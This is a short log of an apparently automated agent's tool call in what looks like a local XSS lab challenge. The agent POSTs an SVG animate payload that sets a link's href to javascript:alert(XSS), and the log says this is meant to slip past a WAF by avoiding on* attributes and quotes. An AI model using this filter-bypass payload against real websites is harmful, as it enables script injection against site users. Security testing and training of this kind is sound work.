# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test svg animate vector without on* prefix or quotes to bypass WAF","directly_call_identifier":"xss_svg_animate_no_on_no_quote","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"POST","post-params":"solution=\u003csvg\u003e\u003canimate href=#to attributeName=href values=javascript:alert(XSS) /\u003e\u003ca id=to\u003eclick\u003c/a\u003e\u003c/svg\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32785/xss25"},"identifier":"xss_svg_animate_bypass","next_movements":[{"id":"test_non_on_vector","op":"doing"}]}
```

